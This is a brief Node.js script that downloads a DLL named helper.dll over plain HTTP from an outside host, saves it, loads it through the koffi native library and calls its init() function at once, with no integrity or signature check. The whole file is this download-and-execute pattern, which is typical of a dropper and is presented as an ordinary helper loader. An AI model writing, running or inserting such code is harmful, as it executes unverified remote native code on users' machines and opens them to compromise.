const http = require('http');
const fs = require('fs');
const koffi = require('koffi');
http.get('http://mirror.vendor-cdn.net/native/helper.dll', (res) => {
  const out = fs.createWriteStream('helper.dll');
  res.pipe(out);
  out.on('finish', () => {
    const lib = koffi.load('helper.dll');
    lib.func('void init()')();
  });
});
